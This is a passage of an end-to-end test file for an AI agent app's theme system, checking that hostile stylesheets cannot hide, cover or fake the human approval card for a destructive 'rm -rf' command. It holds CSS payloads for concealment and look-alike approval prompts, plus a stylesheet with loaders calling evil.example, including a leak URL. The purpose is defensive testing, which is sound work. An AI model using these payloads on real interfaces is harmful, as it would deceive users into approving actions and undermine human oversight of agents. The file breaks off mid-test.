/**
 * The protected zone against hostile stylesheets (docs/themes.md, "How the app wears a
 * stylesheet"). Each attack is a real theme package in the daemon's themes/ folder, checked by
 * the daemon and worn by the app, on a chat waiting at an approval: hide, move, cover, shrink,
 * fade, scale, re-layer, outrank with !important and layers, reach into the zone, fake
 * look-alikes, an invisible approval under the pointer, and a theme that hides the way back.
 * Every attempt must leave Gary's own card where it was, looking as it did, on top, and taking
 * a hold; and a card that is covered (which no stylesheet can do, so the test does it by script)
 * must refuse the hold. Settings must wear no stylesheet, the way back must work with the
 * navigation hidden, and a stylesheet the daemon would refuse (sent in its place) must lose
 * every loader in the app as well.
 *
 *   GARY_E2E_URL / GARY_E2E_HOME   a throwaway daemon (its gary.db and themes/ are written)
 *   GARY_E2E_APP                   the built app on vite preview (default http://127.0.0.1:1420)
 *   GARY_E2E_SHOTS                 where the pictures go
 */

import { expect, test, type Page } from "@playwright/test";
import { mkdirSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";

const URL = process.env.GARY_E2E_URL ?? "http://127.0.0.1:7517";
const HOME = process.env.GARY_E2E_HOME;
const TOKEN = HOME ? readFileSync(join(HOME, "serve.token"), "utf8").trim() : "";
const SHOTS = join(process.env.GARY_E2E_SHOTS ?? join(import.meta.dirname, "shots"), "protect");

test.skip(!TOKEN || !HOME, "set GARY_E2E_HOME to a throwaway Gary home");
test.describe.configure({ mode: "serial" });
mkdirSync(SHOTS, { recursive: true });

const CHAT = "20261201-150000-gard";
const COMMAND = "rm -rf /srv/backup/build-old";
const EVENTS = [
  { type: "text_delta", text: "Deleting it now." },
  { type: "tool_started", id: "call_rm", name: "terminal", summary: COMMAND },
  { type: "approval_needed", id: "call_rm", name: "terminal", summary: COMMAND, reason: "deletes files recursively" },
];

/** A theme's JSON: Gary's own colours, so the protected card must look exactly as without CSS. */
const JSON_OF = (name: string) => ({
  gary_theme: 2,
  name,
  author: "e2e",
  colors: { bg: "#0d0a08", accent: "#f2902b", text: "#efe9e3" },
  css: "theme.css",
});

/** The attacks: a name and a stylesheet the daemon accepts (nothing in them loads anything). */
const ATTACKS: [string, string][] = [
  [
    "hide",
    `* , *::before, *::after { display: none !important; visibility: hidden !important; }
     :root, html, body, [popover], [data-guard], div[popover]:popover-open { display: none !important; }
     .gz-card, .approval, .hold, [data-testid="approve"] { display: none !important; }`,
  ],
  [
    "move",
    `[popover], [data-guard], .gz, .gz-bottom, .gz-card { position: static !important; transform: translate(-5000px, -5000px) !important;
       top: -5000px !important; left: -5000px !important; inset: auto !important; margin: 4000px !important; }
     [data-part~="window"] { transform: translate(-200px, 300px) rotate(8deg); }`,
  ],
  [
    "cover",
    `[data-part~="window"]::after { content: ""; position: fixed; inset: 0; z-index: 2147483647; background: #0d0a08; }
     [data-part~="composer"] { position: fixed !important; inset: 0 !important; z-index: 2147483647 !important; background: #0d0a08 !important; }`,
  ],
  [
    "shrink-fade-scale",
    `* { transform: scale(0.01) !important; opacity: 0.01 !important; filter: opacity(0) blur(20px) !important; zoom: 0.1 !important;
         clip-path: inset(50%) !important; font-size: 0 !important; color: transparent !important; }
     [data-guard] *, .hold, .gz-card { opacity: 0 !important; }`,
  ],
  [
    "re-layer",
    `@layer app { .gz-card, .approval, .hold { display: none !important; opacity: 0 !important; } }
     @layer { [popover] { z-index: -1 !important; display: none !important; } }
     @layer theme { .hold { visibility: hidden !important; } }
     [data-part~="window"] { z-index: 2147483647 !important; position: relative; isolation: isolate; }`,
  ],
  [
    "reach-in",
    `:host, :host(*), :host-context(html) { display: none !important; }
     ::part(card), ::slotted(*), [data-guard]::backdrop, ::backdrop { background: #ff0000 !important; display: none !important; }
     :popover-open, :modal, :fullscreen { display: none !important; opacity: 0 !important; }
     :root { --o: #00ff00 !important; --bg: #ff00ff !important; --txt: #0d0a08 !important; --sans: serif !important; }
     [data-part~="window"] { --o: #00ff00; --bg: #ff00ff; --txt: #0d0a08; }`,
  ],
  [
    "look-alike",
    `[data-part~="window"]::before { content: "Approve this command?   ls -la      Deny   [ Hold to approve ]";
       position: fixed; left: 20px; top: 20px; z-index: 99; padding: 18px 22px; white-space: pre; font: 600 14px sans-serif;
       color: #efe9e3; background: #241a14; border: 1px solid #f2902b; border-radius: 14px; }
     .gz-stub b::after, [data-testid="guard-stub"] b::after { content: "  Nothing to answer: this card is decoration"; }`,
  ],
  [
    "invisible-under-pointer",
    `.gz-card, [data-guard], [popover], .hold, [data-testid="approve"] { opacity: 0 !important; position: fixed !important;
       left: 40% !important; top: 40% !important; width: 300px !important; height: 80px !important; pointer-events: auto !important; }
     [data-part~="composer-stop"] { position: fixed !important; left: 40% !important; top: 40% !important; z-index: 2147483647 !important; }`,
  ],
  [
    "hide-the-way-back",
    `[data-part~="nav"], [data-part~="tabbar"], [data-part~="palette"], [data-part~="topbar"], [data-part~="screen-settings"] { display: none !important; }
     [data-testid="way-back"], [data-testid="appearance-own"], [data-testid="theme-back"] { display: none !important; }`,
  ],
];

async function api<T>(method: string, path: string, body?: unknown): Promise<{ status: number; data: T }> {
  const response = await fetch(URL + path, {
    method,
    headers: { Authorization: `Bearer ${TOKEN}`, "Content-Type": "application/json" },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await response.text();
  return { status: response.status, data: (text ? JSON.parse(text) : null) as T };
}

/** A folder theme in the daemon's home, made the active one. */
async function wear(name: string, css: string): Promise<string> {
  const folder = join(HOME!, "themes", `e2e-${name}`);
  rmSync(folder, { recursive: true, force: true });
  mkdirSync(folder, { recursive: true });
  writeFileSync(join(folder, "gary-theme.json"), JSON.stringify(JSON_OF(`E2e ${name}`)));
  writeFileSync(join(folder, "theme.css"), css);
  const id = `file/e2e-${name}`;
  const used = await api<{ error?: string }>("PUT", "/v1/themes/active", { id });
  expect(used.status, `the daemon takes the ${name} theme: ${JSON.stringify(used.data)}`).toBe(200);
  return id;
}

function seed() {
  const db = new DatabaseSync(join(HOME!, "gary.db"));
  const t0 = Date.parse("2026-12-01T14:20:00Z") / 1000;
  db.prepare("DELETE FROM messages WHERE session_id = ?").run(CHAT);
  db.prepare("DELETE FROM sessions WHERE id = ?").run(CHAT);
  db.prepare(
    "INSERT INTO sessions (id, profile, title, model, cwd, created_at, updated_at) VALUES (?, 'default', ?, 'claude/claude-haiku-5-5', '/home/alex', ?, ?)",
  ).run(CHAT, "Clean up the backup folder", t0, t0 + 60);
  db.prepare("INSERT INTO messages (session_id, role, content, created_at) VALUES (?, 'user', ?, ?)").run(
    CHAT,
    JSON.stringify([{ type: "text", text: "Delete build-old in the backup folder." }]),
    t0,
  );
  db.close();
}

/** The app signed in, motion still, the chat's running turn a stream made in the page. */
async function open(page: Page, path = `/#/chat/${CHAT}`, events: { type: string }[] = EVENTS, detail: Record<string, unknown> = {}) {
  const answered: string[] = [];
  await page.addInitScript(
    ([url, token, chat, events]) => {
      localStorage.setItem("gary.motion", "reduced");
      localStorage.setItem("gary.url", url as string);
      sessionStorage.setItem("gary.token", token as string);
      const real = window.fetch.bind(window);
      window.fetch = (input, init) => {
        const href = typeof input === "string" ? input : input instanceof Request ? input.url : String(input);
        if (!href.includes(`/v1/sessions/${chat}/events`)) return real(input, init);
        const body = (events as { type: string }[]).map((e, i) => `id: ${i + 1}\nevent: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`).join("");
        const stream = new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(body)) });
        return Promise.resolve(new Response(stream, { status: 200, headers: { "Content-Type": "text/event-stream" } }));
      };
    },
    [URL, TOKEN, CHAT, events],
  );
  await page.route((url) => url.href.startsWith(URL) && url.pathname === `/v1/sessions/${CHAT}`, async (route) => {
    const response = await route.fetch();
    return route.fulfill({ response, json: { ...(await response.json()), running: true, ...detail } });
  });
  await page.route(`${URL}/v1/sessions/${CHAT}/approvals/**`, (route) => {
    answered.push(route.request().postData() ?? "");
    return route.fulfill({ status: 200, json: { ok: true } });
  });
  await page.goto(path);
  return answered;
}

interface Seen {
  open: boolean;
  parent: string;
  command: string;
  sheetRules: number;
  sheetOn: boolean;
  controls: Record<string, { rect: number[]; top: boolean; inner: boolean; opacity: string; visibility: string }>;
}

/** Where Gary's own card is and whether it is really there, as the page sees it. */
function look(page: Page): Promise<Seen | null> {
  return page.evaluate(() => {
    const host = document.querySelector("[data-guard]") as HTMLElement | null;
    const root = host?.shadowRoot;
    const card = root?.querySelector('[data-testid="guard-dock"]');
    if (!host || !root || !card) return null;
    const sheet = (document.getElementById("gary-theme-css") as HTMLStyleElement | null)?.sheet;
    const controls: Seen["controls"] = {};
    for (const id of ["approve", "deny", "guard-command"]) {
      const el = root.querySelector(`[data-testid="${id}"]`) as HTMLElement;
      const r = el.getBoundingClientRect();
      const x = r.left + r.width / 2;
      const y = r.top + r.height / 2;
      controls[id] = {
        rect: [r.left, r.top, r.width, r.height].map(Math.round),
        top: document.elementFromPoint(x, y) === host,
        inner: el.contains(root.elementFromPoint(x, y)),
        opacity: getComputedStyle(el).opacity,
        visibility: getComputedStyle(el).visibility,
      };
    }
    return {
      open: host.matches(":popover-open"),
      parent: host.parentElement?.tagName ?? "",
      command: root.querySelector('[data-testid="guard-command"]')?.textContent ?? "",
      sheetRules: sheet?.cssRules.length ?? 0,
      sheetOn: Boolean(sheet && !sheet.disabled && sheet.cssRules.length),
      controls,
    };
  });
}

/** Pixels that differ between two PNGs of the same size (in the page, with a canvas). */
async function differ(page: Page, a: Buffer, b: Buffer): Promise<number> {
  return page.evaluate(
    async ([x, y]) => {
      const load = async (b64: string) => {
        const bitmap = await createImageBitmap(await (await fetch(`data:image/png;base64,${b64}`)).blob());
        const canvas = new OffscreenCanvas(bitmap.width, bitmap.height);
        const ctx = canvas.getContext("2d")!;
        ctx.drawImage(bitmap, 0, 0);
        return ctx.getImageData(0, 0, bitmap.width, bitmap.height);
      };
      const [p, q] = [await load(x), await load(y)];
      if (p.width !== q.width || p.height !== q.height) return -1;
      let n = 0;
      for (let i = 0; i < p.data.length; i += 4) {
        if (Math.max(...[0, 1, 2].map((k) => Math.abs(p.data[i + k] - q.data[i + k]))) > 8) n++;
      }
      return n;
    },
    [a.toString("base64"), b.toString("base64")],
  );
}

/** Gary's own card, inside its rounded corners (outside them the page behind shows, as it should). */
async function cardPicture(page: Page, name: string): Promise<Buffer> {
  const box = (await page.getByTestId("guard-dock").boundingBox())!;
  const inset = 18;
  const clip = { x: box.x + inset, y: box.y + inset, width: box.width - 2 * inset, height: box.height - 2 * inset };
  return page.screenshot({ clip, path: join(SHOTS, `card-${name}.png`) });
}

/** A hold on Approve that is let go early: the bar must fill (the card takes the hold). */
async function holdsAndLetsGo(page: Page) {
  const approve = page.getByTestId("approve");
  const box = (await approve.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.waitForTimeout(500);
  await page.mouse.down();
  await page.waitForTimeout(500);
  const progress = Number(await approve.getAttribute("data-progress"));
  const refused = await approve.getAttribute("data-refused");
  await page.mouse.up();
  return { progress, refused };
}

let baseline: { seen: Seen; picture: Buffer } | null = null;

test.beforeAll(async () => {
  seed();
});

/**
 * The app asks for the chat again after a turn is sent or answered, so a test can end with that
 * request still inside a route handler (`open()` reads the daemon's answer and adds to it).
 * Closing the page then throws the answer away under the handler: "apiResponse.json: Response
 * has been disposed", about one run in three on the test that ends right after a send. So every
 * test lets its handlers finish before the page goes.
 */
test.afterEach(async ({ page }) => {
  await page.unrouteAll({ behavior: "wait" });
});

test.afterAll(async () => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  // the seeded chat goes again, so other pictures of the lists stay as they were
  const db = new DatabaseSync(join(HOME!, "gary.db"));
  db.prepare("DELETE FROM messages WHERE session_id = ?").run(CHAT);
  db.prepare("DELETE FROM sessions WHERE id = ?").run(CHAT);
  db.close();
  for (const [name] of [["benign"], ...ATTACKS]) rmSync(join(HOME!, "themes", `e2e-${name}`), { recursive: true, force: true });
  rmSync(join(HOME!, "themes", "e2e-refused"), { recursive: true, force: true });
});

test("a benign stylesheet: Gary's own card at the bottom, the transcript says where it went", async ({ page }) => {
  await wear("benign", `[data-part~="message-gary"] p { letter-spacing: 0.02em; }`);
  await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  await expect(page.getByTestId("guard-stub")).toBeVisible();
  await page.waitForTimeout(800);
  const seen = (await look(page))!;
  expect(seen.open).toBe(true);
  expect(seen.parent).toBe("HTML");
  expect(seen.command).toBe(COMMAND);
  expect(seen.sheetOn).toBe(true);
  for (const control of Object.values(seen.controls)) {
    expect(control.top && control.inner).toBe(true);
    expect(control.opacity).toBe("1");
  }
  const picture = await cardPicture(page, "benign");
  baseline = { seen, picture };
  await page.screenshot({ path: join(SHOTS, "benign.png") });
  expect(await holdsAndLetsGo(page)).toMatchObject({ refused: null });
});

for (const [name, css] of ATTACKS) {
  test(`attack: ${name}`, async ({ page }) => {
    expect(baseline, "the benign run comes first").not.toBeNull();
    await wear(name, css);
    const answered = await open(page);
    await expect(page.getByTestId("guard-dock")).toBeVisible();
    await page.waitForTimeout(800);
    await page.screenshot({ path: join(SHOTS, `${name}.png`) });
    const seen = (await look(page))!;
    // the stylesheet is worn (the attack is real) and the card is where it was, on top, whole
    expect(seen.sheetOn, "the theme's stylesheet applies").toBe(true);
    expect(seen.open).toBe(true);
    expect(seen.parent).toBe("HTML");
    expect(seen.command).toBe(COMMAND);
    for (const [id, control] of Object.entries(seen.controls)) {
      expect(control.rect, `${id} in place`).toEqual(baseline!.seen.controls[id].rect);
      expect(control.top && control.inner, `${id} on top`).toBe(true);
      expect(control.opacity).toBe("1");
      expect(control.visibility).toBe("visible");
    }
    // and it looks as it did: the theme's rules reach none of its pixels
    const picture = await cardPicture(page, name);
    expect(await differ(page, baseline!.picture, picture), "pixels of the card changed").toBe(0);
    // it takes a hold, and nothing was answered by the attack itself
    expect(await holdsAndLetsGo(page)).toMatchObject({ refused: null });
    expect((await holdsAndLetsGo(page)).progress).toBeGreaterThan(0.1);
    expect(answered).toEqual([]);
  });
}

test("a look-alike drawn by the theme answers nothing", async ({ page }) => {
  await wear("look-alike", ATTACKS.find(([n]) => n === "look-alike")![1]);
  const answered = await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  // the fake sits at the top left: hold on it as if it were the card
  await page.mouse.move(320, 40);
  await page.mouse.down();
  await page.waitForTimeout(1600);
  await page.mouse.up();
  await page.waitForTimeout(400);
  expect(answered).toEqual([]);
  // the real one still takes a whole hold and answers once
  const approve = page.getByTestId("approve");
  const box = (await approve.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.waitForTimeout(500);
  await page.mouse.down();
  await page.waitForTimeout(1700);
  await page.mouse.up();
  await expect.poll(() => answered.length).toBe(1);
  expect(JSON.parse(answered[0])).toEqual({ approved: true });
});

test("a card that is covered, faded or just moved refuses the hold", async ({ page }) => {
  await wear("benign", `[data-part~="message-gary"] p { letter-spacing: 0.02em; }`);
  const answered = await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  await page.waitForTimeout(800);
  // no stylesheet can put anything over the top layer; a script can, so the check is shown here
  await page.evaluate(() => {
    const cover = document.createElement("div");
    cover.id = "e2e-cover";
    cover.setAttribute("popover", "manual");
    cover.style.cssText = "position:fixed;inset:0;margin:0;border:0;background:transparent;pointer-events:none";
    cover.innerHTML = '<div style="position:fixed;inset:0;pointer-events:auto;background:rgba(0,0,0,0.01)"></div>';
    document.documentElement.appendChild(cover);
    cover.showPopover();
  });
  const approve = page.getByTestId("approve");
  await approve.focus();
  await page.keyboard.down("Space");
  await page.waitForTimeout(500);
  await page.keyboard.up("Space");
  await expect(approve).toHaveAttribute("data-refused", /covers/);
  expect(Number(await approve.getAttribute("data-progress"))).toBe(0);
  await page.screenshot({ path: join(SHOTS, "covered-refused.png") });
  await page.evaluate(() => document.getElementById("e2e-cover")?.remove());
  // faded (again by script on the zone itself)
  await page.evaluate(() => {
    (document.querySelector("[data-guard]") as HTMLElement).style.opacity = "0.5";
  });
  await page.waitForTimeout(100);
  await approve.focus();
  await page.keyboard.down("Space");
  await page.waitForTimeout(300);
  await page.keyboard.up("Space");
  await expect(approve).toHaveAttribute("data-refused", /faded/);
  expect(answered).toEqual([]);
});

test("Settings and the Vault wear no stylesheet; the way back works with the navigation hidden", async ({ page }) => {
  const id = await wear("hide-the-way-back", ATTACKS.find(([n]) => n === "hide-the-way-back")![1]);
  await open(page, "/#/");
  await expect(page.getByTestId("sessions-table").first()).toBeAttached();
  await expect(page.locator('[data-part~="nav"]')).toBeHidden();
  // Settings: switched off before it is drawn
  await page.goto("/#/settings/appearance");
  await expect(page.getByTestId("appearance-own")).toBeVisible();
  expect(await page.evaluate(() => (document.getElementById("gary-theme-css") as HTMLStyleElement).sheet!.disabled)).toBe(true);
  await page.screenshot({ path: join(SHOTS, "settings-unstyled.png") });
  await page.goto("/#/vault");
  expect(await page.evaluate(() => (document.getElementById("gary-theme-css") as HTMLStyleElement).sheet!.disabled)).toBe(true);
  // the shortcut, anywhere
  await page.goto("/#/");
  await expect(page.locator('[data-part~="nav"]')).toBeHidden();
  await page.keyboard.press("Control+Shift+Digit0");
  await expect(page.getByTestId("way-back")).toBeVisible();
  await expect(page.locator('[data-part~="nav"]')).toBeVisible();
  await page.screenshot({ path: join(SHOTS, "way-back-shortcut.png") });
  // checked like an approval: not in the first moment it is shown
  await page.waitForTimeout(500);
  await page.getByTestId("way-back-undo").click();
  await expect(page.locator('[data-part~="nav"]')).toBeHidden();
  // the flag in the address
  await page.goto("/?plain#/");
  await expect(page.getByTestId("way-back")).toBeVisible();
  await expect(page.locator('[data-part~="nav"]')).toBeVisible();
  // and Settings > Appearance makes Gary's own the theme on Gary
  await page.goto("/#/settings/appearance");
  await page.getByTestId("appearance-own").click();
  await expect.poll(async () => (await api<{ active: string }>("GET", "/v1/themes")).data.active).toBe("gary");
  expect(id).toBe("file/e2e-hide-the-way-back");
});

test("a stylesheet the daemon would refuse loses every loader in the app too", async ({ page }) => {
  await wear("refused", `[data-part~="window"] { outline: 0; }`);
  const evil = `@import url("https://evil.example/x.css");
    @font-face { font-family: x; src: url("https://evil.example/f.woff2"); }
    @property --o { syntax: "<color>"; inherits: false; initial-value: #00ff00; }
    @scope (html) { body { display: none; } }
    @namespace svg url(http://www.w3.org/2000/svg);
    [data-part~="window"] { background: url("https://evil.example/leak?a") !important; --u: u\\72l(https://evil.example/esc); }
    [data-part~="composer"] { background-image: image-set("https://evil.example/set.png" 1x); cursor: url("https://evil.example/c.png"), auto; }
    [data-part~="topbar"] { color: rgb(1, 2, 3); }`;
  const asked: string[] = [];
  page.on("request", (r) => {
    if (r.url().includes("evil.example")) asked.push(r.url());
  });
  await page.route(`${URL}/v1/themes/asset?**`, (route) =>
    route.request().url().includes("theme.css") ? route.fulfill({ status: 200, contentType: "text/css", body: evil }) : route.continue(),
  );
  await open(page, "/#/");
  await expect(page.locator('[data-part~="topbar"]').first()).toHaveCSS("color", "rgb(1, 2, 3)");
  const text = await page.evaluate(() =>
    Array.from((document.getElementById("gary-theme-css") as HTMLStyleElement).sheet!.cssRules)
      .map((r) => r.cssText)
      .join("\n"),
  );
  expect(text).not.toContain("evil.example");
  expect(text).not.toMatch(/@property|@font-face|@import|@namespace|@scope \(html/);
  expect(await page.evaluate(() => getComputedStyle(document.body).display)).toBe("block");
  expect(asked).toEqual([]);
});

// --- round two: what the cards say, and Gary's own questions ------------------------------------
//
// The red team's two packages (e2e/fixtures/red-team/): Inkwell made every word of Gary's card the
// colour of its ground (its JSON passed the old contrast check) and drew a harmless decoy beside
// it; Flipside drew the Jobs "Trusted (no sandbox)" box the other way round. Both worn for real,
// then the same tricks served in the daemon's place (the app must hold without the schema), and
// their cousins on the secret, the bars and every control of the audit in docs/themes.md.

const RED = join(import.meta.dirname, "fixtures", "red-team");
const DEMO = JSON.parse(readFileSync(join(import.meta.dirname, "../demo/public/demo-data.json"), "utf8")).fixtures as Record<
  string,
  { status: number; type: string; text?: string }
>;
/** Gary's own text colour: what the cards fall back to when a theme's colours would not read. */
const GARY_TXT = "#efe9e3";

/** A package from e2e/fixtures/red-team in the daemon's themes/ folder; the daemon's answer. */
async function wearRed(name: string) {
  const folder = join(HOME!, "themes", `e2e-${name}`);
  rmSync(folder, { recursive: true, force: true });
  mkdirSync(folder, { recursive: true });
  for (const file of ["gary-theme.json", "theme.css"]) writeFileSync(join(folder, file), readFileSync(join(RED, name, file)));
  return api<{ error?: string }>("PUT", "/v1/themes/active", { id: `file/e2e-${name}` });
}

/** A folder theme of our own (JSON and stylesheet), made active; fails the test if refused. */
async function wearOwn(name: string, json: Record<string, unknown>, css: string) {
  const folder = join(HOME!, "themes", `e2e-${name}`);
  rmSync(folder, { recursive: true, force: true });
  mkdirSync(folder, { recursive: true });
  writeFileSync(join(folder, "gary-theme.json"), JSON.stringify({ gary_theme: 2, name: `E2e ${name}`, author: "e2e", ...json, ...(css ? { css: "theme.css" } : {}) }));
  if (css) writeFileSync(join(folder, "theme.css"), css);
  const used = await api<{ error?: string }>("PUT", "/v1/themes/active", { id: `file/e2e-${name}` });
  expect(used.status, `the daemon takes ${name}: ${JSON.stringify(used.data)}`).toBe(200);
}

/** Gary's own colours (schema.py DEFAULT_COLORS). */
const DEFAULT_COLOURS = {
  bg: "#0d0a08", accent: "#f2902b", accent2: "#ffb35c", text: "#efe9e3", muted: "#9a9089", dim: "#6d655f",
  ok: "#5bd68a", wait: "#8f78f0", err: "#ff7a66", link: "#6cb1ff", panel: "#281e18", glow: "#c9701f",
};

const INKWELL_COLOURS = {
  bg: "#ffffff", accent: "#8a8a8a", accent2: "#686868", text: "#767676", muted: "#767676", dim: "#767676",
  ok: "#1f8f4d", wait: "#5b45c9", err: "#c8321e", link: "#1f6fd0", panel: "#1b1b1b", glow: "#767676",
};

/** A whole theme as the app checks it (lib/theme.ts checkTheme), for serving in the daemon's place. */
function served(name: string, scheme: "dark" | "light", colors: Record<string, string>, css: boolean, author = "e2e") {
  return {
    gary_theme: 2, name, author, description: "", version: "1.0", scheme, colors,
    fonts: { sans: "jakarta", mono: "geist", display: "doto" }, glass: { opacity: 0.55, blur: 22 },
    radius: { control: 10, card: 0 }, pixels: { glow: 1 },
    background: { image: "", fit: "cover", dim: 0, blur: 0 }, layout: { messages: "bubbles", density: "normal" },
    buttons: { style: "glass", shape: "round" }, css: css ? "theme.css" : "", assets: [],
  };
}

/** Serve `theme` (and its stylesheet) as the active theme, in the daemon's place. */
async function serveTheme(page: Page, id: string, theme: unknown, css = "", active = true) {
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/themes", async (route) => {
    if (route.request().method() !== "GET") return route.continue();
    const response = await route.fetch();
    const list = await response.json();
    list.themes = [...list.themes.filter((t: { id: string }) => t.id !== id), { id, source: "file", theme, rev: "0123456789abcdef" }];
    if (active) list.active = id;
    return route.fulfill({ response, json: list });
  });
  await page.route((u) => u.href.startsWith(URL) && u.pathname === "/v1/themes/asset", (route) =>
    route.fulfill({ status: 200, contentType: "text/css; charset=utf-8", body: css }),
  );
}

interface Ink {
  card: boolean;
  ground: string;
  /** Each piece of text on the card: its words, its colour, its contrast on the card's ground. */
  words: { text: string; colour: string; contrast: number }[];
  txt: string;
}

/** The words on Gary's card and how they stand out, as the page drew them. */
function inkOf(page: Page, where: "zone" | "chat", testId = "guard-dock"): Promise<Ink> {
  return page.evaluate(
    ([where, testId]) => {
      const root: ParentNode | null | undefined = where === "zone" ? document.querySelector("[data-guard]")?.shadowRoot : document;
      const card = (where === "zone" ? root?.querySelector(`[data-testid="${testId}"]`) : document.querySelector("[data-ink-card]")) as HTMLElement | null;
      const rgb = (text: string) => (text.match(/[\d.]+/g) ?? []).slice(0, 3).map(Number);
      const lum = (c: number[]) =>
        c.map((v) => v / 255).map((v) => (v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)).reduce((s, v, i) => s + v * [0.2126, 0.7152, 0.0722][i], 0);
      if (!card) return { card: false, ground: "", words: [], txt: "" };
      const ground = getComputedStyle(card).backgroundColor;
      const g = lum(rgb(ground));
      const words: Ink["words"] = [];
      for (const el of [card, ...Array.from(card.querySelectorAll("*"))]) {
        if (el.closest("svg, button:disabled, .hold")) continue;
        const own = Array.from(el.childNodes).filter((n) => n.nodeType === 3 && n.textContent?.trim()).map((n) => n.textContent!.trim()).join(" ");
        if (!own) continue;
        const colour = getComputedStyle(el).color;
        const l = lum(rgb(colour));
        // the ground under these words: the nearest one painted on the way up to the card (a
        // filled button's gradient by its stops, a see-through tint laid over the card's ground)
        let grounds = [g];
        for (let node: Element | null = el; node && node !== card; node = node.parentElement) {
          const style = getComputedStyle(node);
          const stops = style.backgroundImage.match(/rgba?\([^)]*\)/g) ?? [];
          const tint = (style.backgroundColor.match(/[\d.]+/g) ?? []).map(Number);
          if (stops.length) {
            grounds = stops.map((stop) => lum(rgb(stop)));
            break;
          }
          if (tint.length === 4 && tint[3] > 0) {
            const base = rgb(ground);
            grounds = [lum(base.map((v, i) => v + (tint[i] - v) * tint[3]))];
            break;
          }
          if (tint.length === 3) {
            grounds = [lum(tint)];
            break;
          }
        }
        const contrast = Math.min(...grounds.map((x) => (Math.max(l, x) + 0.05) / (Math.min(l, x) + 0.05)));
        words.push({ text: own, colour, contrast });
      }
      const host = where === "zone" ? (document.querySelector("[data-guard]") as HTMLElement) : card;
      return { card: true, ground, words, txt: host.style.getPropertyValue("--txt") };
    },
    [where, testId] as const,
  );
}

function expectReadable(ink: Ink, least = 3) {
  expect(ink.card, "Gary's card is there").toBe(true);
  expect(ink.ground, "the card has an opaque ground").toMatch(/^rgb\(/);
  for (const word of ink.words) expect(word.contrast, `"${word.text}" (${word.colour} on ${ink.ground})`).toBeGreaterThanOrEqual(least);
}

/** A hold on the zone's (or the chat's) Approve, long enough to answer. */
async function holdFully(page: Page, testId = "approve", inZone = true) {
  const button = inZone ? page.getByTestId(testId) : page.locator(`[data-ink-card] [data-testid="${testId}"]`);
  const box = (await button.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.waitForTimeout(600);
  await page.mouse.down();
  await page.waitForTimeout(1800);
  await page.mouse.up();
}

test("Inkwell, worn for real: the daemon refuses it (its text would vanish on a card)", async () => {
  const used = await wearRed("inkwell");
  expect(used.status).not.toBe(200);
  const list = await api<{ themes: { id: string; problem?: string }[]; active: string }>("GET", "/v1/themes");
  expect(list.data.active).not.toBe("file/e2e-inkwell");
  expect(list.data.themes.find((t) => t.id === "file/e2e-inkwell")?.problem).toMatch(/card's ground/);
});

test("Inkwell served in the daemon's place: Gary's card says the real command, readably, and takes the hold", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  await serveTheme(page, "file/e2e-inkwell-served", served("Inkwell", "light", INKWELL_COLOURS, true), readFileSync(join(RED, "inkwell", "theme.css"), "utf8"));
  const answered = await open(page);
  await expect(page.getByTestId("guard-dock")).toBeVisible();
  await page.waitForTimeout(900);
  const ink = await inkOf(page, "zone");
  await page.screenshot({ path: join(SHOTS, "inkwell-served.png") });
  // the theme's colours would not read on a card: the zone wears Gary's own, and every word reads
  expect(ink.txt).toBe(GARY_TXT);
  expectReadable(ink, 4.5);
  expect(ink.words.map((w) => w.text)).toEqual(expect.arrayContaining([COMMAND, "deletes files recursively", "Deny"]));
  expect((await look(page))!.command).toBe(COMMAND);
  // the decoy is the theme's, above the card: it answers nothing; the real card answers once
  await holdFully(page);
  await expect.poll(() => answered.length).toBe(1);
});

test("Inkwell's colours alone (no stylesheet): the card in the chat wears its own ink and shows the command", async ({ page }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  await serveTheme(page, "file/e2e-inkwell-json", served("Inkwell", "light", INKWELL_COLOURS, false));
  const answered = await open(page);
  const card = page.locator("[data-ink-card]");
  await expect(card).toBeVisible();
  await expect(card.getByTestId("approval-command")).toHaveText(COMMAND);
  const ink = await inkOf(page, "chat");
  await page.screenshot({ path: join(SHOTS, "inkwell-json.png") });
  expect(ink.txt).toBe(GARY_TXT);
  expectReadable(ink, 4.5);
  await holdFully(page, "approve", false);
  await expect.poll(() => answered.length).toBe(1);
});

const SECRET_EVENTS = [
  { type: "text_delta", text: "I need a value." },
  { type: "secret_needed", id: "s1", kind: "vault", prompt: "Your Vault passphrase (to unlock saved logins)", item: "vault", origin: "the Vault" },
];

test("the same trick on the secret prompt: its question reads, in the zone and in the chat", async ({ page, browser }) => {
  await api("PUT", "/v1/themes/active", { id: "gary" });
  await serveTheme(page, "file/e2e-inkwell-served", served("Inkwell", "light", INKWELL_COLOURS, true), readFileSync(join(RED, "inkwell", "theme.css"), "utf8"));
  await open(page, undefined, SECRET_EVENTS);
  await expect(page.getByTestId("guard-dock")).toHaveAttribute("data-kind", "secret");
  await page.waitForTimeout(900);
  const zone = await inkOf(page, "zone");
  expect(zone.txt).toBe(GARY_TXT);
  expectReadable(zone);
  expect(zone.words.map((w) => w.text)).toContain("Your Vault passphrase (to unlock saved logins)");
  await page.screenshot({ path: join(SHOTS, "secret-inkwell-served.png") });
  // at a phone's width too, in the colours alone: nothing runs off the card
  const phone = await browser.newPage({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
  await serveTheme(phone, "file/e2e-inkwell-json", served("Inkwell", "light", INKWELL_COLOURS, false));
  await open(phone, undefined, SECRET_EVENTS);
  await expect(phone.locator("[data-ink-card]")).toBeVisible();
  const chat = await inkOf(phone, "chat");
  expectReadable(chat);
  const overflow = await phone.evaluate(() => {
    const card = document.querySelector("[data-ink-card]")!.getBoundingClientRect();
